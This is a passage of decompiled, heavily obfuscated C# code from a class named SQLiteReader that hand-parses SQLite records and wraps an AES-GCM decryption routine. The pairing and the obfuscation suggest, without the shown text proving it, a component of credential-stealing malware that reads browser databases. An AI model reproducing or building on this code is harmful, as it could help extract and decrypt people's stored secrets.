										dQEQXVGXIfoCZXrbqPN(BhuNwxfWI7, num4, array2, 0, num15);
										item = array2;
										num4 += num15;
										num14 = 0;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_55dbbd7190274126a63d99f48ec01573 != 0)
										{
											num14 = 0;
										}
										continue;
									case 3:
										goto IL_01ef;
									case 19:
										goto IL_0216;
									case 21:
										item = Rxx2stpMCUSrNy2puHd(aI7NPwUrqA, BhuNwxfWI7, num4, num16);
										num4 += num16;
										goto default;
									case 10:
										goto IL_02a8;
									case 23:
										goto IL_02b6;
									case 14:
										num4 += 4;
										num14 = 8;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a849996e41fa467d89f39224cc60ea65 == 0)
										{
											num14 = 4;
										}
										continue;
									case 16:
										item = null;
										num14 = 29;
										continue;
									case 2:
										item = acZNrlPACZ(num4);
										num4++;
										num14 = 22;
										continue;
									default:
										list.Add(item);
										goto end_IL_048c;
									case 15:
										num4 += 8;
										num14 = 7;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_7bbd988598524750a3ec0c2b83687b12 == 0)
										{
											num14 = 2;
										}
										continue;
									case 9:
										item = PIJNjohd6L(num4);
										num14 = 15;
										continue;
									case 11:
										goto IL_048c;
									case 17:
										goto IL_04d9;
									case 20:
										num4 += 3;
										goto default;
									case 5:
										goto IL_0500;
									case 28:
										item = 0;
										num14 = 27;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_dbe92a4d709649ae94af33da55439deb != 0)
										{
											num14 = 18;
										}
										continue;
									case 6:
										item = YjqNB4B1YB(num4, 6);
										num4 += 6;
										num14 = 8;
										if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_3a8dbd52a6c8440d964257de89bc9c71 == 0)
										{
											num14 = 12;
										}
										continue;
									case 4:
										num4 += 8;
										goto default;
									}
									break;
								}
								goto IL_0150;
								IL_0150:
								if (current == 9)
								{
									item = 1;
									num14 = 22;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_82dddd709066400abe03a0b02fec5ef8 == 0)
									{
										num14 = 26;
									}
									goto IL_00ce;
								}
								goto IL_02b6;
								IL_0500:
								if (current != 1)
								{
									if (current != 2)
									{
										goto IL_015e;
									}
									item = xMtN3vk6gu(num4);
									num4 += 2;
									num14 = 1;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e75fdea7fc304fd4bdae69333a2e493a == 0)
									{
										num14 = 0;
									}
								}
								else
								{
									num14 = 2;
								}
								goto IL_00ce;
								IL_01ef:
								if (current == 6)
								{
									num14 = 9;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_a7ae1cef57e24e9d94d8494b0bc32582 == 0)
									{
										num14 = 9;
									}
									goto IL_00ce;
								}
								goto IL_04d9;
								IL_023d:
								if (current < 13 || current % 2 != 1)
								{
									break;
								}
								num16 = (current - 13) / 2;
								num14 = 21;
								goto IL_00ce;
								IL_02a8:
								int num17;
								if (current % 2 == 0)
								{
									num15 = (current - 12) / 2;
									array2 = new byte[num15];
									num17 = 18;
									goto IL_00ca;
								}
								goto IL_023d;
								IL_04d9:
								if (current == 7)
								{
									item = XWI12Kp8Dwr3Xhrdmq4(num4);
									num14 = 4;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_1b16209f2f554a28b04d58d4b485e52c == 0)
									{
										num14 = 3;
									}
									goto IL_00ce;
								}
								goto IL_0175;
								IL_015e:
								if (current != 3)
								{
									if (current != 4)
									{
										goto IL_0216;
									}
									item = KWWNYnVOUI(num4);
									num14 = 14;
								}
								else
								{
									item = YjqNB4B1YB(num4, 3);
									num14 = 20;
								}
								goto IL_00ce;
								IL_02b6:
								if (current >= 12)
								{
									num14 = 10;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_83c591c4e6b746a69296a1bf7af9b499 == 0)
									{
										num14 = 7;
									}
									goto IL_00ce;
								}
								goto IL_023d;
								IL_00ca:
								num14 = num17;
								goto IL_00ce;
								IL_0175:
								if (current == 8)
								{
									num17 = 28;
									goto IL_00ca;
								}
								goto IL_0150;
								IL_0216:
								if (current == 5)
								{
									num14 = 6;
									if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ae02cb81ab734f7ca8b53c8d3c38b40a == 0)
									{
										num14 = 1;
									}
									goto IL_00ce;
								}
								goto IL_01ef;
								continue;
								end_IL_048c:
								break;
							}
						}
					}
					finally
					{
						((IDisposable)enumerator/*cast due to .constrained prefix*/).Dispose();
					}
					goto case 27;
				case 12:
					num3 = (byte)list[3];
					goto IL_09e6;
				case 2:
					num7 = QNnNfgcMiw(P_0 + 3);
					num2 = 1;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8b27bc03e93945f9afbdd4d2b3e1912e != 0)
					{
						num2 = 1;
					}
					continue;
				case 5:
					text3 = list[2] as string;
					if (text3 != null)
					{
						goto case 21;
					}
					goto case 6;
				case 7:
					num8++;
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_9e71c73daa7044aaabfed909d2785f28 == 0)
					{
						num2 = 22;
					}
					continue;
				case 21:
					if (!(list[3] is int))
					{
						num2 = 25;
						continue;
					}
					goto IL_0634;
				case 22:
					if (num8 >= num7)
					{
						num2 = 19;
						continue;
					}
					array[num8] = QNnNfgcMiw(num6 + 2 * num8);
					num2 = 7;
					continue;
				case 13:
					num4 += num5;
					goto case 26;
				case 19:
					num9 = 0;
					goto case 11;
				case 27:
					if (list.Count == 5)
					{
						num2 = 14;
						if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4899d714891f4bd0a51b7c59d6921660 != 0)
						{
							num2 = 3;
						}
						continue;
					}
					goto case 6;
				case 24:
					EGANkAJsum.Add(new cuQowI8iVRgt22bywKo(num12, text, text2, text3, num13, text4));
					num = 6;
					break;
				case 11:
					if (num9 >= array.Length)
					{
						return true;
					}
					num4 = array[num9];
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_88f932ab9ad24188be3507a0e0e22289 == 0)
					{
						num2 = 0;
					}
					continue;
				case 9:
					enumerator = list2.GetEnumerator();
					num = 4;
					break;
				case 26:
					if (num4 >= num10)
					{
						if (list2.Count == 5)
						{
							num2 = 18;
							continue;
						}
						goto case 6;
					}
					list2.Add((int)Uo0NURQQys(num4, out num5));
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_031242394d9a41a1a406f55e50e874e8 == 0)
					{
						num2 = 13;
					}
					continue;
				case 14:
					text = list[0] as string;
					num2 = 10;
					continue;
				default:
					if (P_0 >= OViNV9iDMJ)
					{
						num2 = 20;
						continue;
					}
					goto IL_073b;
				case 3:
					num12 = (int)Uo0NURQQys(num4, out num5);
					num2 = 12;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_453f9ef766784730b443399b79e99c1d == 0)
					{
						num2 = 23;
					}
					continue;
				case 17:
					num10 = num4 + num11 - num5;
					num2 = 26;
					continue;
				case 25:
					if (list[3] is byte)
					{
						goto IL_0634;
					}
					goto case 6;
				case 18:
					list = new List<object>();
					num2 = 9;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_4e5b2f2d2a2647f08b802ae3025c54f8 != 0)
					{
						num2 = 1;
					}
					continue;
				case 8:
					text2 = list[1] as string;
					if (text2 != null)
					{
						num2 = 5;
						continue;
					}
					goto case 6;
				case 10:
					if (text != null)
					{
						num2 = 8;
						continue;
					}
					goto case 6;
				case 6:
					num9++;
					num2 = 11;
					continue;
				case 20:
					num4 += P_0;
					goto IL_073b;
				case 1:
					num6 = P_0 + 8;
					array = new int[num7];
					num8 = 0;
					goto case 22;
				case 23:
					num4 += num5;
					list2 = new List<int>();
					num2 = 16;
					continue;
				case 15:
					{
						num3 = (int)list[3];
						goto IL_09e6;
					}
					IL_073b:
					Uo0NURQQys(num4, out num5);
					num4 += num5;
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_26f037f5060a44bd95c437dd1569f72b == 0)
					{
						num2 = 3;
					}
					continue;
					IL_09e6:
					num13 = num3;
					num2 = 24;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d817f9350c03405487282710a4f1954c != 0)
					{
						num2 = 19;
					}
					continue;
					IL_0634:
					text4 = list[4] as string;
					if (text4 != null)
					{
						if (list[3] is int)
						{
							num2 = 15;
							continue;
						}
						goto case 12;
					}
					goto case 6;
				}
				break;
			}
		}
	}

	private static string[] eGbNLRZ34t(string P_0)
	{
		List<string> list = new List<string>();
		string[] array = ((Capture)hAahe4pSHbWpaqc6RAo(TUR0EbpKxf3UOa5rIqM(Regex.Match(P_0, "\\((.*?)\\)", RegexOptions.Singleline)), 1)).Value.Split(new char[1] { ',' });
		int num = 1;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_8c04cc63d6fa45c09808165618d470e4 == 0)
		{
			num = 0;
		}
		int num2 = default(int);
		while (true)
		{
			switch (num)
			{
			case 3:
				num2++;
				goto IL_003d;
			case 1:
				num2 = 0;
				goto IL_003d;
			case 2:
				{
					return list.ToArray();
				}
				IL_003d:
				if (num2 >= array.Length)
				{
					num = 2;
					continue;
				}
				break;
			}
			string value = ((Capture)hAahe4pSHbWpaqc6RAo(((Match)cGJfZBpGeW0Oso7OBYs(BdtrvXpLOtTtptukQ97(array[num2]), "^\\s*(\\w+)")).Groups, 1)).Value;
			list.Add(value);
			num = 3;
		}
	}

	private static L8OEhSNpLAprZRJn9ta ex3NGvxHy7<L8OEhSNpLAprZRJn9ta>(int P_0, string P_1)
	{
		if (P_0 >= HCuNqRs5g3.Count)
		{
			throw new ArgumentOutOfRangeException("index");
		}
		int num = sXJNoE24M5.IndexOf(P_1);
		if (num == -1)
		{
			throw new Exception("Could not find column '" + P_1 + "'");
		}
		object obj = HCuNqRs5g3[P_0].eoN8B2okm9[num];
		if (obj == null)
		{
			return default(L8OEhSNpLAprZRJn9ta);
		}
		if (typeof(L8OEhSNpLAprZRJn9ta) == typeof(long) && obj is int)
		{
			return (L8OEhSNpLAprZRJn9ta)(object)(long)(int)obj;
		}
		if (typeof(L8OEhSNpLAprZRJn9ta) == typeof(int) && obj is long)
		{
			return (L8OEhSNpLAprZRJn9ta)(object)(int)(long)obj;
		}
		return (L8OEhSNpLAprZRJn9ta)obj;
	}

	private static long Uo0NURQQys(int P_0, out int P_1)
	{
		long num = 0L;
		P_1 = 0;
		int num2 = 1;
		if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_e75fdea7fc304fd4bdae69333a2e493a != 0)
		{
			num2 = 1;
		}
		int num3 = default(int);
		byte b = default(byte);
		while (true)
		{
			switch (num2)
			{
			case 1:
				num3 = 0;
				goto case 2;
			case 2:
				if (num3 < 9)
				{
					b = BhuNwxfWI7[P_0 + num3];
					num = (num << 7) | (b & 0x7F);
					num2 = 4;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_48b49a19c588467ea8af58d6e35e3a2e != 0)
					{
						num2 = 4;
					}
				}
				else
				{
					num2 = 0;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_ed08ec4c29f04d56a359cb000b34bd97 != 0)
					{
						num2 = 0;
					}
				}
				continue;
			case 4:
				P_1++;
				if ((b & 0x80) != 0)
				{
					num2 = 3;
					if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_265064fda61f4798aee4a86bfe0838b9 == 0)
					{
						num2 = 3;
					}
					continue;
				}
				break;
			case 3:
				num3++;
				num2 = 2;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_d105e99737da43778cb5a2490a8aa075 != 0)
				{
					num2 = 0;
				}
				continue;
			}
			break;
		}
		return num;
	}

	private static ulong YjqNB4B1YB(int P_0, int P_1)
	{
		if (P_1 > 8 || P_1 == 0)
		{
			return 0uL;
		}
		ulong num = 0uL;
		int num2 = P_1 - 1;
		int num3 = 2;
		int num4 = default(int);
		while (true)
		{
			switch (num3)
			{
			default:
				num = (num << 8) | BhuNwxfWI7[P_0 + num4];
				num3 = 4;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_130a4f42769b4159bdfd1df4f42ff1bc != 0)
				{
					num3 = 1;
				}
				break;
			case 4:
				num4++;
				num3 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_fa696acb46434152bc843d7fd4ea66e4 == 0)
				{
					num3 = 1;
				}
				break;
			case 2:
				num4 = 0;
				num3 = 3;
				break;
			case 1:
			case 3:
				if (num4 > num2)
				{
					return num;
				}
				goto default;
			}
		}
	}

	private static long PIJNjohd6L(int P_0)
	{
		return (long)YjqNB4B1YB(P_0, 8);
	}

	private static int KWWNYnVOUI(int P_0)
	{
		return (int)YjqNB4B1YB(P_0, 4);
	}

	private static ushort QNnNfgcMiw(int P_0)
	{
		return (ushort)YjqNB4B1YB(P_0, 2);
	}

	private static short xMtN3vk6gu(int P_0)
	{
		return (short)WY0GUZppZ9SvlFFCnm3(P_0, 2);
	}

	private static byte acZNrlPACZ(int P_0)
	{
		return BhuNwxfWI7[P_0];
	}

	private static double B5hN0witdu(int P_0)
	{
		return dtjsecpUCLkKJe9biK4(BhuNwxfWI7, P_0);
	}

	static SQLiteReader()
	{
		int num = 3;
		int num2 = num;
		while (true)
		{
			switch (num2)
			{
			case 1:
				sXJNoE24M5 = new List<string>();
				num2 = 4;
				break;
			case 3:
				jrtxoAM3Ka8sl6FpDcw.VABMchanGb();
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_097f6095eb29451384d9f57394f0cbbe != 0)
				{
					num2 = 2;
				}
				break;
			case 2:
				Qv7JmOpBxynKxjNdlTf();
				num2 = 1;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_95cdf70b94d54ad281e1bb9345539ee3 != 0)
				{
					num2 = 0;
				}
				break;
			default:
				voCNelgaRH = 0;
				return;
			case 4:
				HCuNqRs5g3 = new List<uv8kWi8pjLFVSPuuTd4>();
				EGANkAJsum = new List<cuQowI8iVRgt22bywKo>();
				aI7NPwUrqA = Encoding.UTF8;
				OViNV9iDMJ = 65536;
				num2 = 0;
				if (_003CModule_003E_007B9a1473d4_002D8ea0_002D4929_002Db234_002D6fdf4b73fcd0_007D.m_f0975f283de5419296cdf056f28d40f6.m_6f70d4d093924489abcd666343430d8a != 0)
				{
					num2 = 0;
				}
				break;
			}
		}
	}

	internal static void EAAERLG6KFoVJmApXyo(object P_0)
	{
		tjFNJNKgoM((byte[])P_0);
	}

	internal static bool XF1YVHG28qWmGZTxKEU(object P_0)
	{
		return fPMNZRjxWM((string)P_0);
	}

	internal static object cwSUngGOCfOpMxgJ1U6()
	{
		return Encoding.UTF8;
	}

	internal static object MpununG17X07nxiUahu(object P_0, object P_1)
	{
		return ((Encoding)P_0).GetString((byte[])P_1);
	}

	internal static object XvnrQnG4bFd8Xw04tkU(object P_0, object P_1)
	{
		return (string?)P_0 + (string?)P_1;
	}

	internal static void fiUOdQGRvagGpnPUHfA(object P_0, object P_1)
	{
		((TextWriter)P_0).WriteLine((string?)P_1);
	}

	internal static void dQEQXVGXIfoCZXrbqPN(object P_0, int P_1, object P_2, int P_3, int P_4)
	{
		Array.Copy((Array)P_0, P_1, (Array)P_2, P_3, P_4);
	}

	internal static object G2Ag9eG5HTHALc4EjwB(object P_0, object P_1, object P_2, object P_3)
	{
		return CryptoModule.DecryptAESGCM((byte[])P_0, (byte[])P_1, (byte[])P_2, (byte[])P_3);
	}

	internal static bool ej5FOqGlIoDfIIR0rPv()
	{
		return rYuT7fGaj0hsQym4cLy == null;
	}

	internal static SQLiteReader fUWV0eGHHotYvKdNSCg()
	{
		return rYuT7fGaj0hsQym4cLy;
	}

	internal static bool v2WogOGmBS9TiKMbqV3(int P_0)
	{
		return xVKNMtqWVY(P_0);
	}

	internal static bool WAKF7TGg6hRtxOGX71M(object P_0, object P_1)
	{
		return (string?)P_0 == (string?)P_1;
	}

	internal static object SM6qHaGTn3I9jZQ5Jjw(object P_0, object P_1)
	{
		return string.Format((string)P_0, P_1);
	}

	internal static int mL9xFhGIhnbZYRNO6WQ(object P_0)
	{
		return ((List<uv8kWi8pjLFVSPuuTd4>)P_0).Count;
	}

	internal static ushort Y59AH2GQ4ZAVtCFYchM(int P_0)
	{
		return QNnNfgcMiw(P_0);
	}

	internal static object vtdLrWGAbxoTSUeUs2V()
	{
		return Encoding.Unicode;
	}

	internal static object EJZcgQGtnl0IZXG2o8O()
	{
		return Encoding.BigEndianUnicode;
	}

	internal static void r3lZ2mGnDpJpbZtOTL7(object P_0)
	{
		((List<uv8kWi8pjLFVSPuuTd4>)P_0).Clear();
	}

	internal static void FwlmkjGzNZa9VJX3ZsU(object P_0)
	{
		((List<string>)P_0).Clear();
	}

	internal static object whpuQjpJeMcEOZLTcpO(object P_0)
	{
		return ((string)P_0).ToLower();
	}

	internal static object YclpJhpNlk2phyAZyJS(object P_0)
	{
		return eGbNLRZ34t((string)P_0);
	}

	internal static bool SmGHTrpZmqDY4NvwtkT(int P_0)
	{
		return THdNuVfRG2(P_0);
	}

	internal static int kOednIpuDeEXbYputgR(int P_0)
	{
		return KWWNYnVOUI(P_0);
	}

	internal static bool pjXZBJpiknHKCiWBYiq(int P_0)
	{
		return ethNS2tbbU(P_0);
	}

	internal static double XWI12Kp8Dwr3Xhrdmq4(int P_0)
	{
		return B5hN0witdu(P_0);
	}

	internal static object Rxx2stpMCUSrNy2puHd(object P_0, object P_1, int P_2, int P_3)
	{
		return ((Encoding)P_0).GetString((byte[])P_1, P_2, P_3);
	}

	internal static object TUR0EbpKxf3UOa5rIqM(object P_0)
	{
		return ((Match)P_0).Groups;
	}

	internal static object hAahe4pSHbWpaqc6RAo(object P_0, int P_1)
	{
		return ((GroupCollection)P_0)[P_1];
	}

	internal static object BdtrvXpLOtTtptukQ97(object P_0)
	{
		return ((string)P_0).Trim();
	}

	internal static object cGJfZBpGeW0Oso7OBYs(object P_0, object P_1)
	{
		return Regex.Match((string)P_0, (string)P_1);
	}

	internal static ulong WY0GUZppZ9SvlFFCnm3(int P_0, int P_1)
	{
		return YjqNB4B1YB(P_0, P_1);
	}

	internal static double dtjsecpUCLkKJe9biK4(object P_0, int P_1)
	{
		return BitConverter.ToDouble((byte[])P_0, P_1);
	}

	internal static void Qv7JmOpBxynKxjNdlTf()
	{
		XU91ICSMIUXLwtJ44QM.xR0PMLbeVc();
	}
}
